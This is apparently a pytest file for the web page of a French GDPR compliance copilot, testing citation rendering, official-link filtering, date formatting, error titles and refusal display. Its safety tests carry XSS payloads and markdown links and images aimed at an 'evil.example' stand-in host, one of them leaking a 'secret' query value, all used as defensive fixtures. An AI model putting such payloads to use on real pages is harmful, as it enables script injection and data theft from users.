"""Offline tests for what the web page shows (compliance_copilot.web): real wordings, nothing unsafe, nothing hidden.
FastAPI is not needed here; the server itself is tested in test_app.py."""

import re
from pathlib import Path

import pytest

from compliance_copilot import web
from compliance_copilot.adequacy import ADEQUACY_NOTE
from compliance_copilot.index import SearchResult
from compliance_copilot.llm import LOCAL_MODE, Generation, LLMError
from compliance_copilot.privacy import refusal_message
from compliance_copilot.rag import ABSTENTION, REFUSAL, CitationCheck, Extract, RagAnswer, build_sources

EXTRACT = "Le responsable du traitement notifie la violation dans les meilleurs délais et, si possible, 72 heures au plus tard"
GDPR = "https://eur-lex.europa.eu/legal-content/FR/TXT/?uri=CELEX:02016R0679-20160504"


def passage(number: str, title: str, part: str | None = None, url: str = "", unit: str = "article") -> SearchResult:
    metadata = {"regulation": "RGPD", "regulation_ref": "règlement (UE) 2016/679", "unit_type": unit, "number": number, "title": title,
                "part": part, "source_url": url or f"{GDPR}#art_{number}", "version_date": "2016-05-04"}
    return SearchResult(rank=1, score=0.6, id=f"gdpr:art_{number}", metadata=metadata,
                        text=f"RGPD, article {number}\n\n1. {EXTRACT}.\n2. Suite <b>du</b> texte.")


def rag_answer(text: str, cited=(1,), **changes) -> RagAnswer:
    passages = [passage("33", "Notification à l'autorité de contrôle"), passage("34", "Communication à la personne", "paragraphe 1")]
    values = {
        "question": "J'ai eu une fuite de données : que faire ?", "text": text, "raw_text": text,
        "extracts": [Extract(1, EXTRACT, True, 1)], "refused": False, "passages": passages,
        "sources": build_sources(passages, list(cited)), "citations": CitationCheck(list(cited), []), "warnings": [],
        "generation": Generation(text, 100, 10, 0.5, 20.0, False), "search_seconds": 12.2, "generation_seconds": 4.13,
    }
    return RagAnswer(**{**values, **changes})


# ---------------------------------------------------------------- safety


@pytest.mark.parametrize("attack", [
    "<script>alert(1)</script>",
    '<img src=x onerror="alert(1)">',
    "![suivi](https://evil.example/?q=secret)",
    "[cliquez ici](https://evil.example)",
    '<a href="javascript:alert(1)">lien</a>',
    "« <iframe src='https://evil.example'></iframe> trois mots »",
    "**<svg onload=alert(1)>**",
])
def test_nothing_written_by_a_model_becomes_html_a_link_or_an_image(attack):
    payload = web.answer_payload(rag_answer(f"Oui {attack} [1].\n- {attack}\n1. {attack}", question=attack, warnings=[attack], notes=[attack]), attack)
    shown = payload["answer_html"] + "".join(note["html"] for note in payload["notes"])
    for tag in ("<script", "<img", "<iframe", "<svg", 'href="javascript', 'href="https://evil', "onerror=\"", "src='"):
        assert tag not in shown.lower()


def test_only_the_two_escaped_fields_are_written_as_html_by_the_page():
    """Everything else (question, extracts, warnings, passages…) is written by app.js with textContent: always plain characters."""
    script = (Path(web.__file__).parent / "static" / "app.js").read_text(encoding="utf-8")
    assert re.findall(r"\.innerHTML = (.+);", script) == ["data.answer_html", "note.html"]
    assert not re.search(r"outerHTML|insertAdjacentHTML|document\.write|eval\(", script)


@pytest.mark.parametrize("url", [
    "javascript:alert(1)", "http://eur-lex.europa.eu/x", "https://eur-lex.europa.eu.evil.example/x", "https://evil.example/eur-lex.europa.eu",
    "https://user@eur-lex.europa.eu/x", "https://eur-lex.europa.eu:8443/x", "//eur-lex.europa.eu/x", "https://[bad", "",
])
def test_only_official_https_addresses_become_links(url):
    assert not web.official_link(url)
    assert web.link(url, "Lire") == "Lire"


def test_every_source_of_the_corpus_is_an_official_link():
    from compliance_copilot.sources import SOURCES

    assert all(web.official_link(f"{source.eurlex_url}#art_5") for source in SOURCES)


# ---------------------------------------------------------------- answer and proof


def test_the_answer_points_to_its_sources_and_highlights_only_the_exact_words_of_the_law():
    shown = web.answer_html(rag_answer(
        "Oui, prévenez la CNIL « 72 heures au plus tard » [1].\n\nVous avez « trois mois pour le faire » [1]."
    ))
    assert '<mark>« 72 heures au plus tard »</mark><span class="cc-cite">\u00a0<a class="cc-ref" href="#source-1"' in shown
    style = (Path(web.__file__).parent / "static" / "app.css").read_text(encoding="utf-8")
    assert re.search(r"\.cc-cite \{\s*white-space: nowrap;", style)  # the number never goes alone to the next line
    assert "« trois mois pour le faire »" in shown and shown.count("<mark>") == 1  # this quote is in no verified extract


def test_lists_and_bold_are_laid_out():
    shown = web.answer_html(rag_answer("Trois cas :\n- **premier** cas\n- deuxième cas\nPuis :\n1. un\n2. deux"))
    assert shown == ("<p>Trois cas :</p><ul><li><strong>premier</strong> cas</li><li>deuxième cas</li></ul>"
                     "<p>Puis :</p><ol><li>un</li><li>deux</li></ol>")


def test_a_citation_without_source_stays_as_it_is():
    assert "[9]" in web.answer_html(rag_answer("Oui [9]."))
    assert "[2]" in web.answer_html(rag_answer("Oui [2]."))  # passage 2 is not cited: it has no card to point to


@pytest.mark.parametrize(("text", "shown"), [
    ("**« 72 heures au plus tard »** [1]", "<strong><mark>« 72 heures au plus tard »</mark></strong>"),
    ("**Délai : « 72 heures au plus tard » au plus** [1]", "<strong>Délai : <mark>« 72 heures au plus tard »</mark> au plus</strong>"),
    ("**« trois mois pour le faire »**", "<strong>« trois mois pour le faire »</strong>"),
    ("**gras** puis « 72 heures au plus tard » et **fin**", "<strong>gras</strong> puis <mark>« 72 heures au plus tard »</mark> et <strong>fin</strong>"),
])
def test_bold_around_a_quote_leaves_no_star_on_the_page(text, shown):
    line = web.answer_html(rag_answer(text))
    assert shown in line and "**" not in line


def test_each_cited_source_has_its_extract_its_article_and_its_link():
    payload = web.answer_payload(rag_answer("Oui [1]."), "Sig.")
    source, other = payload["sources"][0], payload["others"][0]
    assert len(payload["sources"]) == 1 and source["place"] == "RGPD, article 33" and source["title"] == "Notification à l'autorité de contrôle"
    assert [extract["text"] for extract in source["extracts"]] == [EXTRACT]
    assert source["url"] == f"{GDPR}#art_33" and source["version_date"] == "4 mai 2016"
    assert other["place"] == "RGPD, article 34, paragraphe 1" and "extracts" not in other  # read but not cited


def test_a_cited_source_without_extract_has_none_to_show():
    assert web.answer_payload(rag_answer("Oui [2].", cited=(2,)), "Sig.")["sources"][0]["extracts"] == []


def test_an_extract_found_off_the_point_is_not_shown_as_a_proof():
    extracts = [Extract(1, EXTRACT, True, 1, useful=False), Extract(1, "introuvable", False)]
    shown = lambda answer: [source["extracts"] for source in web.answer_payload(answer, "Sig.")["sources"] if source["extracts"]]
    assert shown(rag_answer("Oui [1].")) and not shown(rag_answer("Oui [1].", extracts=extracts))
    assert not shown(rag_answer(REFUSAL, refused=True))


@pytest.mark.parametrize(("changes", "title"), [
    ({"text": ABSTENTION, "abstained": True}, "Le copilote préfère ne pas répondre"),
    ({"text": REFUSAL, "refused": True}, "Les textes trouvés ne permettent pas de répondre"),
])
def test_a_refusal_is_presented_as_a_refusal_without_any_proof(changes, title):
    payload = web.answer_payload(rag_answer(**{"cited": (), "warnings": ["Vérifiez ce point."], **changes}), "Sig.")
    assert payload["refusal"]["title"] == title and payload["answer_html"] == "" and payload["sources"] == []
    assert payload["warnings"] == ["Vérifiez ce point."]
    assert web.no_answer(rag_answer("Oui [1].")) is None


def test_every_warning_is_sent_and_counted():
    payload = web.answer_payload(rag_answer("Oui [1].", warnings=["Premier.", "Second."]), "Sig.")
    assert payload["warnings"] == ["Premier.", "Second."] and payload["stats"]["warning_count"] == 2


def test_the_adequacy_note_keeps_its_official_link():
    shown = web.answer_payload(rag_answer("Oui [1].", notes=[ADEQUACY_NOTE]), "Sig.")["notes"][0]["html"]
    assert 'href="https://commission.europa.eu/' in shown and shown.count("<a ") == 1


# ---------------------------------------------------------------- times and messages


def test_the_times_name_only_the_steps_that_took_place():
    assert web.times_text(rag_answer("Oui [1].")) == "Réponse en 16 s : recherche 12 s, rédaction 4,1 s."
    shown = web.times_text(rag_answer("Oui [1].", rewrite_seconds=1.0, judge_seconds=2.0, wait_seconds=25.0))
    assert shown == ("Réponse en 19 s : reformulation 1,0 s, recherche 12 s, rédaction 4,1 s, contrôle 2,0 s. "
                     "Attente des limites de l'API en plus : 25 s.")


def test_dates_are_written_in_french():
    assert [web.french_date(date) for date in ("2026-07-27", "2016-01-01", "inconnue", "2016-13-01")] == [
        "27 juillet 2026", "1er janvier 2016", "inconnue", "2016-13-01"]


def test_messages_of_the_core_say_what_to_do_on_the_page_not_on_the_command_line():
    for message in (refusal_message(["une adresse e-mail"], "Groq"), f"Clé absente : ajoutez X, ou revenez au mode local avec {LOCAL_MODE}."):
        shown = web.page_message(message)
        assert "--backend" not in shown and "« Sur cet ordinateur » en haut de la page" in shown


@pytest.mark.parametrize(("message", "title"), [
    ("Ollama ne répond pas sur http://localhost:11434 (refus). Lancez l'application Ollama.", "Ollama est arrêté"),
    ("Clé absente : ajoutez GROQ_API_KEY=… dans le fichier .env", "La clé de l'API manque"),
    ("Quota de l'API atteint pour aujourd'hui : il faudrait attendre 40 min.", "Le quota gratuit du jour est atteint"),
    ("L'index n'existe pas encore : lancez d'abord scripts\\build_index.py.", "Les textes de loi ne sont pas encore préparés"),
    ("L'API https://api.groq.com/openai/v1 ne répond pas (délai).", "Le service distant ne répond pas"),
    (str(LLMError("autre chose")), "Le copilote n'a pas pu répondre"),
])
def test_errors_have_a_plain_title(message, title):
    assert web.error_title(message) == title


def test_the_example_questions_are_known_ones():
    from compliance_copilot.config import EVAL_DIR
    from compliance_copilot.evaluation import load_questions

    known = {question.question for question in load_questions(EVAL_DIR / "questions_v0.jsonl")}
    assert len(web.EXAMPLES) == 3 and set(web.EXAMPLES) <= known


# ---------------------------------------------------------------- structured JSON payload


def test_answer_payload_sanitizes_html_and_filters_unofficial_urls():
    attack = '<script>alert(1)</script> [clic](https://evil.example)'
    bad_passage = passage("33", "Notification", url="https://evil.example/fake")
    answer = rag_answer(
        f"Oui {attack} [1].",
        question=attack,
        passages=[bad_passage, passage("34", "Communication", "paragraphe 1")],
        sources=build_sources([bad_passage, passage("34", "Communication", "paragraphe 1")], [1]),
        warnings=[attack],
        notes=[f"{ADEQUACY_NOTE} https://evil.example/phish"],
    )
    payload = web.answer_payload(answer, "Signature test.")
    assert "<script" not in payload["answer_html"].lower()
    assert 'href="https://evil' not in payload["answer_html"].lower()
    assert payload["sources"][0]["url"] == ""  # non-official URL dropped
    assert payload["others"][0]["url"].startswith("https://eur-lex.europa.eu/")
    assert 'href="https://commission.europa.eu/' in payload["notes"][0]["html"]
    assert 'href="https://evil.example' not in payload["notes"][0]["html"]
    assert payload["stats"]["cited_count"] == 1 and payload["stats"]["extract_count"] == 1


def test_answer_payload_folds_long_extracts_and_handles_refusals():
    long_extract = " ".join(f"mot{i}" for i in range(95))
    answer = rag_answer("Oui [1].", extracts=[Extract(1, long_extract, True, 1)])
    payload = web.answer_payload(answer, "Sig.")
    item = payload["sources"][0]["extracts"][0]
    assert item["folded"] is True and item["word_count"] == 95 and item["text"] == long_extract
    assert len(item["preview"].split()) == web.EXTRACT_PREVIEW_WORDS

    refused = web.answer_payload(rag_answer(REFUSAL, cited=(), refused=True), "Sig.")
    assert refused["refusal"]["title"] == "Les textes trouvés ne permettent pas de répondre"
    assert refused["sources"] == [] and refused["answer_html"] == "" and len(refused["others"]) == 2


def test_short_place_formats_articles_paragraphs_and_annexes():
    assert web.short_place({"unit_type": "article", "number": "45", "part": "paragraphe 1"}) == "Art. 45 §1"
    assert web.short_place({"unit_type": "article", "number": "44", "part": None}) == "Art. 44"
    assert web.short_place({"unit_type": "annex", "number": "III", "part": None}) == "Ann. III"
    for part, label in (("paragraphe 1 bis", "Art. 5 §1 bis"), ("paragraphe 2, points a) à i)", "Art. 5 §2"), ("définition 34", "Art. 5 déf. 34")):
        assert web.short_place({"unit_type": "article", "number": "5", "part": part}) == label
    assert web.short_place({"unit_type": "annex", "number": "III", "part": "point 4"}) == "Ann. III point 4"


def test_two_paragraphs_of_the_same_article_count_as_one_article():
    def at(number, unit="article", regulation="AI Act"):
        return {"regulation": regulation, "unit_type": unit, "number": number}

    assert web.cited_label([at("50"), at("50")]) == "1 article"
    assert web.cited_label([at("5"), at("5", regulation="RGPD")]) == "2 articles"
    assert web.cited_label([at("6"), at("26"), at("III", "annex")]) == "2 articles et 1 annexe"
    assert web.cited_label([]) == "Aucun article cité"
